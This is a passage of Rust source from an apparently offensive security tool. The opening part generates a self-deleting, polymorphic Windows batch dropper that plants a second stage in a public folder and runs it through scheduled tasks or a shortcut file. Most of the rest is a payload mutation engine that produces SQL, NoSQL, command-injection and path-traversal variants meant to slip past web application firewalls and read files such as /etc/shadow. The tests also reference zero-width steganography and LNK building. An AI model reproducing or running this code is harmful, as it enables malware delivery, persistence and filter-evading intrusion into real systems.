del "{vbs_name}" >nul 2>&1

echo Scheduling final trigger...
{time_calc_loop}
schtasks /create /sc ONCE /st %FUTURE_TIME% /tn "{task_name}" /tr "{task_cmd}" /f >nul 2>&1
if %errorlevel% neq 0 (
    echo [!] Task creation failed. Admin rights might be needed or schedule time invalid.
    echo [*] Fallback: Executing LNK immediately...
    start "" "{lnk_name}"
)
del "%~f0" >nul 2>&1
"#,
        vbs_echo_lines = vbs_content
            .lines()
            .map(|l| format!("echo {}", l))
            .collect::<Vec<_>>()
            .join("\n"),
        vbs_name = vbs_helper_name,
        time_calc_loop = time_calc_loop,
        task_name = task2_name,
        task_cmd = task2_cmd,
        lnk_name = stage3_lnk_name
    );

    let target_dir = "%PUBLIC%\\Libraries";
    let stage2_escaped = escape_bat_echo(&stage2_content_raw);

    format!(
        r#"@echo off
setlocal EnableDelayedExpansion
:: Polymorphic Junk
{junk_comments}
set "{v_dir}={target_dir}"
if not exist "!{v_dir}!" mkdir "!{v_dir}!"
cd /d "!{v_dir}!"

echo [*] Dropping Stage 2...
(
{stage2_lines}
) > "{stage2_file}"

echo [*] Scheduling Stage 2...
for /f "usebackq delims=" %%T in (`powershell -Command "get-date (get-date).addMinutes({delay1}) -Format HH:mm"`) do set "FUTURE_TIME=%%T"

schtasks /create /sc ONCE /st !FUTURE_TIME! /tn "{task1_name}" /tr "cmd /c start /min \"\" \"!{v_dir}!\{stage2_file}\"" /f

echo [+] Dropper complete. Payload chain initiated.
timeout /t 3 >nul
del "%~f0" >nul 2>&1
"#,
        junk_comments = generate_junk_comments(),
        v_dir = random_var(),
        target_dir = target_dir,
        stage2_lines = stage2_escaped,
        stage2_file = stage2_bat_name,
        delay1 = delay1_mins,
        task1_name = task1_name
    )
}

// ============================================================================
//  PAYLOAD MUTATION ENGINE — WAF bypass and injection testing
//  (Merged from payload_mutator.rs)
// ============================================================================

/// Category of payload — determines which mutations are applicable
#[derive(Debug, Clone, Copy, PartialEq)]
pub(crate) enum PayloadCategory {
    SQLi,
    NoSQLi,
    CMDi,
    Traversal,
}

/// Configuration for mutation behavior
#[derive(Debug, Clone)]
pub(crate) struct MutatorConfig {
    pub depth: usize,
    pub max_variants_per_seed: usize,
    pub max_total: usize,
    pub traversal_max_depth: usize,
    pub exhaustive_encoding: bool,
}

impl Default for MutatorConfig {
    fn default() -> Self {
        Self {
            depth: 3,
            max_variants_per_seed: 15,
            max_total: 500,
            traversal_max_depth: 15,
            exhaustive_encoding: true,
        }
    }
}

/// Generate mutated payloads from seeds.
/// Returns deduplicated set of all unique payloads (seeds + mutations).
pub(crate) fn mutate_payloads(
    seeds: &[String],
    category: PayloadCategory,
    config: &MutatorConfig,
) -> Vec<String> {
    let mut all = HashSet::new();

    // Enforce `max_total` including the seeds themselves: the previous code
    // inserted every seed first, so a seed list larger than the cap blew
    // straight past it before any mutation-side check ran.
    let mut current_gen: Vec<String> = Vec::new();
    for s in seeds {
        if all.len() >= config.max_total {
            break;
        }
        if all.insert(s.clone()) {
            current_gen.push(s.clone());
        }
    }

    for _ in 0..config.depth {
        let mut next_gen = Vec::new();

        for payload in &current_gen {
            let mutations = apply_all_mutations(payload, category, config);
            for m in mutations {
                if all.len() >= config.max_total {
                    break;
                }
                if all.insert(m.clone()) {
                    next_gen.push(m);
                }
            }
            if all.len() >= config.max_total {
                break;
            }
        }

        if next_gen.is_empty() {
            break;
        }

        if next_gen.len() > config.max_total / 2 {
            let mut truncated = next_gen;
            let limit = config.max_total / 2;
            if truncated.len() > limit {
                truncated.truncate(limit);
            }
            current_gen = truncated;
        } else {
            current_gen = next_gen;
        }
    }

    if category == PayloadCategory::Traversal {
        let traversal_expanded = expand_traversal_depths(seeds, config);
        for t in traversal_expanded {
            if all.len() >= config.max_total {
                break;
            }
            all.insert(t);
        }
    }

    let mut result: Vec<String> = all.into_iter().collect();
    result.sort();
    result
}

fn apply_all_mutations(
    payload: &str,
    category: PayloadCategory,
    config: &MutatorConfig,
) -> Vec<String> {
    let limit = config.max_variants_per_seed;
    // Pre-allocate with a cap to prevent unbounded intermediate growth
    let cap = limit.min(10_000);
    let mut results = Vec::with_capacity(cap);

    macro_rules! extend_capped {
        ($iter:expr) => {
            if results.len() < cap {
                results.extend($iter.into_iter().take(cap - results.len()));
            }
        };
    }

    extend_capped!(mutator_encode_url(payload));
    extend_capped!(mutator_encode_double_url(payload));
    extend_capped!(mutator_encode_unicode_escape(payload));
    extend_capped!(mutator_encode_html_entities(payload));
    extend_capped!(mutator_encode_hex(payload));
    extend_capped!(mutator_encode_octal(payload));
    extend_capped!(mutator_encode_utf8_overlong(payload));

    if config.exhaustive_encoding && results.len() < cap {
        for encoded in mutator_encode_url(payload) {
            extend_capped!(mutator_encode_url(&encoded));
        }
        for encoded in mutator_encode_double_url(payload) {
            extend_capped!(mutator_encode_url(&encoded));
        }
        extend_capped!(mutator_encode_mixed_partial(payload));
    }

    extend_capped!(swap_whitespace(payload));
    extend_capped!(boundary_wrap(payload));
    extend_capped!(null_byte_append(payload));

    match category {
        PayloadCategory::SQLi => {
            extend_capped!(sql_comment_inject(payload));
            extend_capped!(sql_case_toggle(payload));
            extend_capped!(sql_concat_split(payload));
            extend_capped!(sql_version_comment(payload));
            extend_capped!(sql_alternative_syntax(payload));
            extend_capped!(sql_hex_encode_strings(payload));
        }
        PayloadCategory::NoSQLi => {
            extend_capped!(nosql_operator_variants(payload));
            extend_capped!(nosql_unicode_escape(payload));
            extend_capped!(nosql_bracket_variants(payload));
            extend_capped!(nosql_operator_wrap(payload));
            extend_capped!(nosql_type_coercion(payload));
        }
        PayloadCategory::CMDi => {
            extend_capped!(cmd_separator_variants(payload));
            extend_capped!(cmd_variable_expansion(payload));
            extend_capped!(cmd_quoting_tricks(payload));
            extend_capped!(cmd_wildcard_bypass(payload));
        }
        PayloadCategory::Traversal => {
            extend_capped!(traversal_encoding_variants(payload));
            extend_capped!(traversal_os_variants(payload));
            extend_capped!(traversal_null_extension(payload));
            extend_capped!(traversal_double_dot_variants(payload));
        }
    }

    let mut seen = HashSet::new();
    let mut unique = Vec::new();
    for r in results {
        if r != *payload && seen.insert(r.clone()) {
            unique.push(r);
            if unique.len() >= limit {
                break;
            }
        }
    }
    unique
}

// --- Universal Encoding Mutations (prefixed with mutator_ to avoid name collision) ---

fn mutator_encode_url(payload: &str) -> Vec<String> {
    let full = payload
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() {
                c.to_string()
            } else {
                c.to_string()
                    .as_bytes()
                    .iter()
                    .map(|b| format!("%{:02X}", b))
                    .collect::<String>()
            }
        })
        .collect::<String>();

    let selective = payload
        .chars()
        .map(|c| match c {
            '\'' | '"' | ' ' | ';' | '|' | '&' | '<' | '>' | '(' | ')' | '/' | '\\' | '{' | '}'
            | '$' | '`' | '!' | '#' | '%' | '=' | '.' => c
                .to_string()
                .as_bytes()
                .iter()
                .map(|b| format!("%{:02X}", b))
                .collect::<String>(),
            _ => c.to_string(),
        })
        .collect::<String>();

    vec![full, selective]
}

fn mutator_encode_double_url(payload: &str) -> Vec<String> {
    let mut double = String::with_capacity(payload.len().saturating_mul(5));
    let mut utf8 = [0u8; 4];
    for c in payload.chars() {
        if c.is_ascii_alphanumeric() {
            double.push(c);
        } else {
            for b in c.encode_utf8(&mut utf8).as_bytes() {
                let [hi, lo] = crate::native::hex::byte_to_upper(*b);
                double.push_str("%25");
                double.push(char::from(hi));
                double.push(char::from(lo));
            }
        }
    }
    vec![double]
}

fn mutator_encode_unicode_escape(payload: &str) -> Vec<String> {
    let unicode = payload
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == ' ' {
                c.to_string()
            } else {
                format!("\\u{:04X}", u32::from(c))
            }
        })
        .collect::<String>();

    let iis_unicode = payload
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() {
                c.to_string()
            } else {
                format!("%u{:04X}", u32::from(c))
            }
        })
        .collect::<String>();

    vec![unicode, iis_unicode]
}

fn mutator_encode_html_entities(payload: &str) -> Vec<String> {
    let html = payload
        .chars()
        .map(|c| match c {
            '<' => "&lt;".to_string(),
            '>' => "&gt;".to_string(),
            '"' => "&quot;".to_string(),
            '\'' => "&#39;".to_string(),
            '&' => "&amp;".to_string(),
            _ if !c.is_ascii_alphanumeric() && c != ' ' => format!("&#{};", u32::from(c)),
            _ => c.to_string(),
        })
        .collect::<String>();

    let hex_html = payload
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == ' ' {
                c.to_string()
            } else {
                format!("&#x{:X};", u32::from(c))
            }
        })
        .collect::<String>();

    vec![html, hex_html]
}

fn mutator_encode_hex(payload: &str) -> Vec<String> {
    let hex = payload
        .bytes()
        .map(|b| format!("\\x{:02x}", b))
        .collect::<String>();
    vec![hex]
}

fn mutator_encode_octal(payload: &str) -> Vec<String> {
    let octal = payload
        .bytes()
        .map(|b| format!("\\{:03o}", b))
        .collect::<String>();
    vec![octal]
}

fn mutator_encode_utf8_overlong(payload: &str) -> Vec<String> {
    let overlong = payload
        .chars()
        .map(|c| match c {
            '/' => "%c0%af".to_string(),
            '.' => "%c0%ae".to_string(),
            '\\' => "%c1%9c".to_string(),
            _ => c.to_string(),
        })
        .collect::<String>();

    let overlong2 = payload
        .chars()
        .map(|c| match c {
            '/' => "%e0%80%af".to_string(),
            '.' => "%e0%80%ae".to_string(),
            _ => c.to_string(),
        })
        .collect::<String>();

    vec![overlong, overlong2]
}

fn mutator_encode_mixed_partial(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    let chars: Vec<char> = payload.chars().collect();
    let mut special_idx = 0;

    let mixed1: String = chars
        .iter()
        .map(|&c| {
            if !c.is_ascii_alphanumeric() && c != ' ' {
                special_idx += 1;
                if special_idx % 2 == 0 {
                    c.to_string()
                        .as_bytes()
                        .iter()
                        .map(|b| format!("%{:02X}", b))
                        .collect::<String>()
                } else {
                    c.to_string()
                }
            } else {
                c.to_string()
            }
        })
        .collect();
    results.push(mixed1);

    special_idx = 0;
    let mixed2: String = chars
        .iter()
        .map(|&c| {
            if !c.is_ascii_alphanumeric() && c != ' ' {
                special_idx += 1;
                if special_idx % 2 == 1 {
                    c.to_string()
                        .as_bytes()
                        .iter()
                        .map(|b| format!("%{:02X}", b))
                        .collect::<String>()
                } else {
                    c.to_string()
                }
            } else {
                c.to_string()
            }
        })
        .collect();
    results.push(mixed2);

    results
}

// --- Whitespace & Boundary Mutations ---

fn swap_whitespace(payload: &str) -> Vec<String> {
    let alternatives = ["\t", "%09", "%0a", "%0d", "%20", "/**/", "+", "%0b", "%0c"];
    let mut results = Vec::new();
    for alt in &alternatives {
        let swapped = payload.replace(' ', alt);
        if swapped != *payload {
            results.push(swapped);
        }
    }
    results
}

fn boundary_wrap(payload: &str) -> Vec<String> {
    vec![
        format!("%0a{}", payload),
        format!("%0d%0a{}", payload),
        format!("\n{}", payload),
        format!("\r\n{}", payload),
        format!("{}{}", "\x0c", payload),
        format!("{}{}", "\x0b", payload),
        format!(" {}", payload),
        format!("{}  ", payload),
    ]
}

fn null_byte_append(payload: &str) -> Vec<String> {
    vec![
        format!("{}%00", payload),
        format!("{}\x00", payload),
        format!("{}%00%00", payload),
        format!("%00{}", payload),
    ]
}

// --- SQL Injection Mutations ---

fn sql_comment_inject(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    let chars: Vec<char> = payload.chars().collect();
    if chars.len() > 2 {
        for (idx, pair) in chars.windows(2).enumerate() {
            if let [prev, curr] = *pair
                && prev.is_alphabetic()
                && curr.is_alphabetic()
            {
                let split = idx + 1;
                if let Some((prefix, rest)) = chars.split_at_checked(split) {
                    let mut new = String::with_capacity(payload.len().saturating_add(4));
                    new.extend(prefix);
                    new.push_str("/**/");
                    new.extend(rest);
                    results.push(new);
                }
            }
        }
    }

    let keywords = [
        "SELECT", "UNION", "FROM", "WHERE", "OR", "AND", "ORDER", "INSERT", "UPDATE", "DELETE",
        "DROP",
    ];
    let upper = payload.to_uppercase();
    for kw in &keywords {
        if upper.contains(kw) && kw.len() >= 2 {
            let mid = kw.len() / 2;
            let (kw_a, kw_b) = split_at_boundary(kw, mid);
            let split_kw = format!("{}/**/{}", kw_a, kw_b);
            results.push(replace_case_insensitive(payload, kw, &split_kw));
        }
    }

    results.push(payload.replace("UNION", "/*!50000 UNION*/"));
    results.push(payload.replace("SELECT", "/*!50000 SELECT*/"));
    results.push(format!("{}-- ", payload));
    results.push(format!("{}#", payload));
    results.push(format!("{}--+-", payload));
    results.push(format!("{};--", payload));
    results.push(format!("{}/*", payload));

    results
}

fn sql_case_toggle(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    let chars: Vec<char> = payload.chars().collect();

    let toggle1: String = chars
        .iter()
        .enumerate()
        .map(|(i, c)| {
            if i % 2 == 0 {
                c.to_lowercase().to_string()
            } else {
                c.to_uppercase().to_string()
            }
        })
        .collect();
    results.push(toggle1);

    let toggle2: String = chars
        .iter()
        .enumerate()
        .map(|(i, c)| {
            if i % 2 == 1 {
                c.to_lowercase().to_string()
            } else {
                c.to_uppercase().to_string()
            }
        })
        .collect();
    results.push(toggle2);

    let mut rng = rand::rng();
    let random_case: String = chars
        .iter()
        .map(|c| {
            if c.is_alphabetic() {
                let options = [true, false];
                if *options.choose(&mut rng).unwrap_or(&true) {
                    c.to_uppercase().to_string()
                } else {
                    c.to_lowercase().to_string()
                }
            } else {
                c.to_string()
            }
        })
        .collect();
    results.push(random_case);

    results
}

fn sql_concat_split(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    if payload.len() >= 4 {
        // char-boundary split: a raw `len()/2` byte index would panic on a
        // multi-byte-UTF-8 payload.
        let mid = char_boundary_mid(payload);
        let (head, tail) = split_at_boundary(payload, mid);
        results.push(format!("CONCAT('{}','{}')", head, tail));
        results.push(format!("'{}'+'{}'", head, tail));
        results.push(format!("'{}'||'{}'", head, tail));
        if payload.len() <= 20 {
            let chr_str: String = payload
                .bytes()
                .map(|b| format!("CHR({})", b))
                .collect::<Vec<_>>()
                .join("||");
            results.push(chr_str);
        }
    }
    results
}

fn sql_version_comment(payload: &str) -> Vec<String> {
    let versions = ["50000", "50001", "40100", "40000", "99999"];
    versions
        .iter()
        .map(|v| format!("/*!{} {} */", v, payload))
        .collect()
}

fn sql_alternative_syntax(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    let upper = payload.to_uppercase();

    if upper.contains("OR") {
        results.push(replace_case_insensitive(payload, "OR", "||"));
        results.push(replace_case_insensitive(payload, "OR 1=1", "OR 2>1"));
        results.push(replace_case_insensitive(payload, "OR 1=1", "OR 'a'='a'"));
        results.push(replace_case_insensitive(payload, "OR 1=1", "OR 1 LIKE 1"));
        results.push(replace_case_insensitive(
            payload,
            "OR 1=1",
            "OR 1 BETWEEN 0 AND 2",
        ));
    }
    if upper.contains("AND") {
        results.push(replace_case_insensitive(payload, "AND", "&&"));
    }
    if upper.contains('=') {
        results.push(payload.replace('=', " LIKE "));
        results.push(payload.replace('=', " REGEXP "));
    }

    results
}

fn sql_hex_encode_strings(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    if payload.contains('\'') || payload.contains('"') {
        let hex_encoded = payload
            .chars()
            .map(|c| {
                if c == '\'' || c == '"' || c == ' ' {
                    c.to_string()
                } else if c.is_alphabetic() {
                    c.to_string()
                        .as_bytes()
                        .iter()
                        .map(|b| format!("0x{:02X}", b))
                        .collect::<String>()
                } else {
                    c.to_string()
                }
            })
            .collect::<String>();
        results.push(hex_encoded);
    }
    results
}

// --- NoSQL Injection Mutations ---

fn nosql_operator_variants(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    let operators = [
        ("$ne", "$not"),
        ("$gt", "$gte"),
        ("$gt", "$nin"),
        ("$where", "$expr"),
        ("$ne", "$exists"),
    ];
    for (from, to) in &operators {
        if payload.contains(from) {
            results.push(payload.replace(from, to));
        }
    }
    results.push(format!("[{}]", payload));
    results.push(payload.replace("null", "[]"));
    results.push(payload.replace("null", "\"\""));
    results.push(payload.replace("null", "0"));
    results.push(payload.replace("true", "1"));
    results
}

fn nosql_unicode_escape(payload: &str) -> Vec<String> {
    let unicode = payload
        .chars()
        .map(|c| {
            if c == '$' || c == '.' || c == '{' || c == '}' {
                format!("\\u{:04X}", u32::from(c))
            } else {
                c.to_string()
            }
        })
        .collect::<String>();
    vec![unicode]
}

/// Bracket / query-string operator-injection variants. PHP and Express's
/// `qs`/`body-parser` parse `key[$ne]=x` into `{key:{$ne:x}}`, so wrapping the
/// payload in operator brackets bypasses string-only filters.
fn nosql_bracket_variants(payload: &str) -> Vec<String> {
    let ops = ["$ne", "$gt", "$gte", "$lt", "$regex", "$nin", "$exists"];
    let mut results = Vec::with_capacity(ops.len() * 2);
    for op in &ops {
        results.push(format!("[{}]={}", op, payload));
        results.push(format!("{{\"{}\":{}}}", op, payload));
    }
    results
}

/// Operator-wrapping variants: embed the payload inside server-evaluated
/// operators (`$where`/`$regex`/`$expr`) plus the classic always-true bypasses.
fn nosql_operator_wrap(payload: &str) -> Vec<String> {
    let escaped = payload.replace('"', "\\\"");
    vec![
        format!("{{\"$where\":\"{}\"}}", escaped),
        format!("{{\"$regex\":\"{}\"}}", escaped),
        format!(
            "{{\"$expr\":{{\"$eq\":[\"{}\",\"{}\"]}}}}",
            escaped, escaped
        ),
        "{\"$gt\":\"\"}".to_string(),
        "{\"$ne\":null}".to_string(),
    ]
}

/// JSON type-coercion variants — present the payload as a different JSON type
/// (array, `$in` set, quoted vs unquoted) to dodge type-aware validators.
fn nosql_type_coercion(payload: &str) -> Vec<String> {
    let trimmed = payload.trim();
    let mut results = vec![
        format!("[{}]", trimmed),
        format!("{{\"$in\":[{}]}}", trimmed),
    ];
    if let Some(inner) = trimmed.strip_prefix('"').and_then(|s| s.strip_suffix('"')) {
        results.push(inner.to_string());
    } else {
        results.push(format!("\"{}\"", trimmed));
    }
    results
}

// --- Command Injection Mutations ---

fn cmd_separator_variants(payload: &str) -> Vec<String> {
    let separators = [
        ";", "|", "||", "&&", "&", "\n", "\r\n", "%0a", "%0d%0a", "`", "$()",
    ];
    let mut results = Vec::new();

    for sep in &separators {
        for orig in [";", "|", "&", "`"] {
            if payload.contains(orig) {
                results.push(payload.replacen(orig, sep, 1));
            }
        }
    }

    for sep in &separators {
        results.push(format!(
            "{}{}",
            sep,
            payload.trim_start_matches([';', '|', '&', ' '])
        ));
    }

    results
}

fn cmd_variable_expansion(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    if payload.contains("id") {
        results.push(payload.replace("id", "${IFS}id"));
        results.push(payload.replace("id", "i${x}d"));
        results.push(payload.replace("id", "'i''d'"));
    }
    if payload.contains("cat") {
        results.push(payload.replace("cat", "c${x}at"));
        results.push(payload.replace("cat", "'c''a''t'"));
        results.push(payload.replace("cat", "c\\at"));
    }
    if payload.contains("passwd") {
        results.push(payload.replace("passwd", "pas${x}swd"));
        results.push(payload.replace("passwd", "p'a's's'w'd"));
    }
    results.push(payload.replace(' ', "${IFS}"));
    results.push(payload.replace(' ', "$IFS$9"));
    results.push(payload.replace(' ', "{,,}"));
    results.push(payload.replace(' ', "%20"));

    results
}

fn cmd_quoting_tricks(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    let chars: Vec<char> = payload.chars().collect();
    if chars.len() > 2 {
        for (i, pair) in chars.windows(2).enumerate().skip(1) {
            if let [curr, next] = *pair
                && curr.is_alphabetic()
                && next.is_alphabetic()
                && let Some((prefix, rest)) = chars.split_at_checked(i + 1)
            {
                let mut new = String::with_capacity(payload.len().saturating_add(2));
                new.extend(prefix);
                new.push_str("''");
                new.extend(rest);
                results.push(new);
                if results.len() >= 5 {
                    break;
                }
            }
        }
    }

    let backslashed: String = chars
        .iter()
        .enumerate()
        .map(|(i, c)| {
            if c.is_alphabetic() && i > 0 && i % 3 == 0 {
                format!("\\{}", c)
            } else {
                c.to_string()
            }
        })
        .collect();
    results.push(backslashed);

    results
}

fn cmd_wildcard_bypass(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    if payload.contains("/etc/passwd") {
        results.push(payload.replace("/etc/passwd", "/etc/pass??"));
        results.push(payload.replace("/etc/passwd", "/etc/pas*"));
        results.push(payload.replace("/etc/passwd", "/e?c/p?ss?d"));
    }
    if payload.contains("cat") {
        results.push(payload.replace("cat", "/bin/c?t"));
        results.push(payload.replace("cat", "/bin/ca*"));
    }
    results
}

// --- Path Traversal Mutations ---

fn traversal_encoding_variants(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    let dot_dot_slash_encodings = [
        "../",
        "..\\",
        "..%2f",
        "..%5c",
        "%2e%2e/",
        "%2e%2e%2f",
        "%2e%2e\\",
        "%2e%2e%5c",
        "..%252f",
        "..%255c",
        "%252e%252e%252f",
        "%c0%ae%c0%ae/",
        "%c0%ae%c0%ae%c0%af",
        "%e0%80%ae%e0%80%ae/",
        "%e0%80%ae%e0%80%ae%e0%80%af",
        "..%c0%af",
        "..%ef%bc%8f",
        "．．／",
        "．．/",
        "..%u002f",
        "..%u005c",
        "....//",
        "..../",
        "..\\/",
        "..%00/",
        "..;/",
    ];

    for encoding in &dot_dot_slash_encodings {
        let rebuilt = payload.replace("../", encoding).replace("..\\", encoding);
        if rebuilt != *payload {
            results.push(rebuilt);
        }
    }

    results
}

fn traversal_os_variants(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    let linux_files = [
        "/etc/passwd",
        "/etc/shadow",
        "/etc/hosts",
        "/proc/self/environ",
        "/proc/self/cmdline",
        "/proc/1/cwd",
        "/var/log/auth.log",
        "/etc/issue",
        "/etc/motd",
    ];
    let windows_files = [
        "\\windows\\win.ini",
        "\\windows\\system.ini",
        "\\boot.ini",
        "\\inetpub\\wwwroot\\web.config",
        "\\windows\\system32\\drivers\\etc\\hosts",
    ];

    let prefix = extract_traversal_prefix(payload);
    for file in &linux_files {
        results.push(format!("{}{}", prefix, file));
    }
    for file in &windows_files {
        results.push(format!("{}{}", prefix.replace('/', "\\"), file));
    }
    results
}

fn traversal_null_extension(payload: &str) -> Vec<String> {
    let extensions = [
        ".php", ".html", ".jsp", ".asp", ".aspx", ".txt", ".xml", ".json", ".log",
    ];
    let mut results = Vec::new();
    for ext in &extensions {
        results.push(format!("{}%00{}", payload, ext));
        results.push(format!("{}\x00{}", payload, ext));
    }
    results.push(format!("{}%2500", payload));
    results
}

fn traversal_double_dot_variants(payload: &str) -> Vec<String> {
    let mut results = Vec::new();
    let patterns = [
        ("../", "....//"),
        ("../", "....\\\\//"),
        ("../", "..%00/"),
        ("../", "..%0d/"),
        ("../", "..%0a/"),
        ("../", ".%2e/"),
        ("../", "%2e./"),
        ("../", "..%09/"),
        ("../", "..;/"),
    ];
    for (from, to) in &patterns {
        let rebuilt = payload.replace(from, to);
        if rebuilt != *payload {
            results.push(rebuilt);
        }
    }
    results
}

fn expand_traversal_depths(seeds: &[String], config: &MutatorConfig) -> Vec<String> {
    let mut results = Vec::new();
    let target_files = [
        "etc/passwd",
        "etc/shadow",
        "etc/hosts",
        "proc/self/environ",
        "windows/win.ini",
        "windows/system.ini",
        "boot.ini",
    ];
    let separators = ["../", "..\\", "..%2f", "..%5c", "%2e%2e/", "%2e%2e%2f"];

    for depth in 1..=config.traversal_max_depth {
        for sep in &separators {
            let prefix = sep.repeat(depth);
            for file in &target_files {
                results.push(format!("{}{}", prefix, file));
            }
        }
    }

    for seed in seeds {
        if let Some(file) = extract_traversal_target(seed) {
            for depth in 1..=config.traversal_max_depth {
                results.push(format!("{}{}", "../".repeat(depth), file));
                results.push(format!("{}{}", "..\\".repeat(depth), file));
                results.push(format!("{}{}", "..%2f".repeat(depth), file));
            }
        }
    }

    results
}

// --- Mutator Utility Helpers ---

fn replace_case_insensitive(text: &str, from: &str, to: &str) -> String {
    if from.is_empty() {
        return text.to_string();
    }
    let pattern = regex::escape(from);
    match regex::Regex::new(&format!("(?i){}", pattern)) {
        Ok(re) => re.replace(text, to).into_owned(),
        Err(e) => {
            tracing::warn!("replace_case_insensitive: failed to compile regex: {e}");
            text.to_string()
        }
    }
}

fn extract_traversal_prefix(payload: &str) -> String {
    let mut prefix = String::new();
    let mut rest = payload;
    loop {
        if let Some(after) = rest.strip_prefix("../") {
            prefix.push_str("../");
            rest = after;
        } else if let Some(after) = rest.strip_prefix("..\\") {
            prefix.push_str("..\\");
            rest = after;
        } else {
            break;
        }
    }
    if prefix.is_empty() {
        "../../../".to_string()
    } else {
        prefix
    }
}

fn extract_traversal_target(payload: &str) -> Option<String> {
    let cleaned = payload
        .replace("..\\", "../")
        .replace("..%2f", "../")
        .replace("..%5c", "../");
    let (_, target) = cleaned.rsplit_once("../")?;
    if target.is_empty() {
        None
    } else {
        Some(target.to_string())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn round_trip(payload: &[u8]) {
        let encoded = encode_zero_width(payload);
        let decoded = decode_zero_width(&encoded);
        assert_eq!(decoded, payload); // audit-allow: test
    }

    #[test]
    fn zero_width_round_trips_every_residue() {
        // Hits every (8N mod 3) padding case: 0,1,2 bits trailing.
        for n in 0..=24 {
            let payload: Vec<u8> = (0..n)
                .map(|i| u8::try_from(i).unwrap_or(0).wrapping_mul(31))
                .collect();
            round_trip(&payload);
        }
    }

    #[test]
    fn zero_width_decoder_skips_host_text() {
        let payload = b"hidden\x00\xff";
        let stego = format!("prefix {} suffix", encode_zero_width(payload));
        let decoded = decode_zero_width(&stego);
        assert_eq!(decoded, payload); // audit-allow: test
    }

    #[test]
    fn zero_width_decoder_handles_empty() {
        assert_eq!(decode_zero_width(""), Vec::<u8>::new()); // audit-allow: test
        assert_eq!(decode_zero_width("no zero width here"), Vec::<u8>::new()); // audit-allow: test
    }

    #[test]
    fn lnk_bytes_match_declared_link_flags() {
        // Non-ASCII + an astral character: character counts (UTF-16 code
        // units) differ from byte counts, which is where the old writer broke.
        let target = "\\\\server\\share\\caf\u{e9}\u{1f600}";
        let icon = "%SystemRoot%\\System32\\SHELL32.dll";
        let bytes = build_lnk_bytes(target, icon).expect("lnk should build"); // audit-allow: test
        // LinkFlags at header offset 20.
        let flags = u32::from_le_bytes(bytes[20..24].try_into().expect("flags slice")); // audit-allow: test
        assert_eq!(flags, 0x0000_0189); // audit-allow: test
        // HasLinkInfo / HasWorkingDir must be clear: none emitted.
        assert_eq!(flags & 0x0000_0004, 0); // audit-allow: test
        assert_eq!(flags & 0x0000_0020, 0); // audit-allow: test
        assert_ne!(flags & LINK_FLAG_IS_UNICODE, 0); // audit-allow: test
        // Walk the layout a parser would: 76-byte header, empty IDList,
        // then Name and IconLocation counted strings, ending exactly at EOF.
        let idlist = u16::from_le_bytes(bytes[76..78].try_into().expect("idlist")); // audit-allow: test
        assert_eq!(idlist, 2); // audit-allow: test
        let mut pos = 78usize;
        let mut strings = Vec::new();
        for _ in 0..2 {
            let count = usize::from(u16::from_le_bytes(
                bytes[pos..pos + 2].try_into().expect("count slice"), // audit-allow: test
            ));
            pos += 2;
            let units: Vec<u16> = bytes[pos..pos + count * 2]
                .chunks_exact(2)
                .map(|c| match c {
                    [lo, hi] => u16::from_le_bytes([*lo, *hi]),
                    _ => 0,
                })
                .collect();
            pos += count * 2;
            strings.push(String::from_utf16_lossy(&units));
        }
        assert_eq!(pos, bytes.len()); // audit-allow: test
        assert_eq!(strings.first().map(String::as_str), Some(target)); // audit-allow: test
        assert_eq!(strings.get(1).map(String::as_str), Some(icon)); // audit-allow: test
    }

    #[test]
    fn mutator_cap_includes_seeds() {
        let seeds: Vec<String> = (0..10).map(|i| format!("seed{i} ")).collect();
        let cfg = MutatorConfig {
            depth: 2,
            max_variants_per_seed: 5,
            max_total: 3,
            traversal_max_depth: 2,
            exhaustive_encoding: false,
        };
        let out = mutate_payloads(&seeds, PayloadCategory::SQLi, &cfg);
        assert_eq!(out.len(), 3); // audit-allow: test
        for s in seeds.iter().take(3) {
            assert!(out.contains(s)); // audit-allow: test
        }
    }

    #[test]
    fn url_encoding_preserves_binary_bytes_without_lossy_replacement() {
        let out = apply_encodings(&[0xff, b'A'], &[EncodingType::UrlEncode]).expect("url encode"); // audit-allow: test
        assert_eq!(out, "%FFA"); // audit-allow: test
    }

    #[test]
    fn traversal_prefix_and_target_helpers_handle_mixed_separators() {
        assert_eq!(extract_traversal_prefix("../../etc/passwd"), "../../"); // audit-allow: test
        let win_prefix = extract_traversal_prefix("../..\\windows\\win.ini");
        assert_eq!(win_prefix, "../..\\"); // audit-allow: test
        assert_eq!(extract_traversal_prefix("plain.txt"), "../../../"); // audit-allow: test
        let t1 = extract_traversal_target("..\\..%2fetc/passwd");
        assert_eq!(t1.as_deref(), Some("etc/passwd")); // audit-allow: test
        assert_eq!(extract_traversal_target("../../"), None); // audit-allow: test
    }
}
